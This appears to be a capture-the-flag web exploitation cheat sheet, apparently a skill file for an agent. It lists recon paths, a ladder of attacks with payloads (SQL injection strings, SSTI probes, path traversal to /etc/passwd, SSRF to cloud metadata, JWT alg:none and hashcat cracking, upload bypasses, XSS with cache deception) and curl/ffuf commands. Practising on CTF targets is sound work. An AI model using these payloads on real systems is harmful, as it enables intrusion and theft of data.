# Web Exploitation

**When:** you have a URL / netcat http / source code / Docker compose

## Sweep in addition to the normal sweep (do this before firing an exploit)

1. `robots.txt`, `sitemap.xml`, `/debug`, `/health`, `/api`
2. `.git/HEAD` — 404 vs 200 is the first signal (if 200 -> dump with `git-dumper`)
3. backup dirs: `/_baks/`, `/_backup/`, `/backup/`, `*.bak`, `*.old`, `*~`, `/src/`, `/app/`
4. cookies + JS bundles (search: `api`, `admin`, `token`, `secret`, `fetch(`)
5. if there is a bot / report URL -> think XSS + cache immediately
6. read `challenge.json` + the README hint to the end first

## Ladder (cheap -> expensive)

1. default creds / hardcoded secret / JWT in JS
2. IDOR + path traversal (`?file=../secret/flag.txt` — use raw `../`, do not encode `%2F` unless necessary)
3. SQLi (`'` -> error; `' OR 1=1-- -`; JSON login: `{"username":"admin'-- -"}`)
4. SSTI (`{{7*7}}` -> 49; then `{{config}}` / `{{flag}}` / `__class__` chain)
5. LFI (`../../etc/passwd`, `/proc/self/fd/N`, log poison)
6. file upload (`.phtml`, double ext, magic bytes, path in filename)
7. SSRF (`http://127.0.0.1/`, `169.254.169.254`, `file://`) + redirect allowlist bypass
8. JWT (`alg:none`, weak HMAC -> hashcat 16500, `kid` traversal) / deserialization / pickle
9. XSS + bot + cache deception (prime `GET /e/id` -> `POST /review ref=/e/id`)
10. race / TOCTOU / second-order

## Common misses

- WAF blocks the UA -> add `-A "Mozilla/5.0"` before concluding the exploit is wrong
- login works but no flag -> inspect role/claims next; do not stop at the dashboard
- you need a persistent session -> always use `requests.Session()` (cookies must stick)
- the flag may be a file name in a backup dir, not the file body

## Commands

```bash
curl -si http://TARGET/ | head -40
curl -s -X POST http://TARGET/login -H 'Content-Type: application/json' \
     -d '{"username":"admin'\''-- -","password":"x"}'
ffuf -u http://TARGET/FUZZ -w wordlist.txt -mc 200,301,302,403
python ${SKILL_DIR}/tools/jwt_tool.py <JWT> -T      # tamper / crack
```

## Lessons

- `references/lessons/2026-tctt.md` (backup dir, LFI->JWT forge)
- `references/lessons/2026-stdio-quals.md` (origin bypass, second-order SQLi, XSS+cache, open redirect)
- `references/lessons/2026-cspp.md` (SQLi JSON, SSTI, SSRF, traversal)
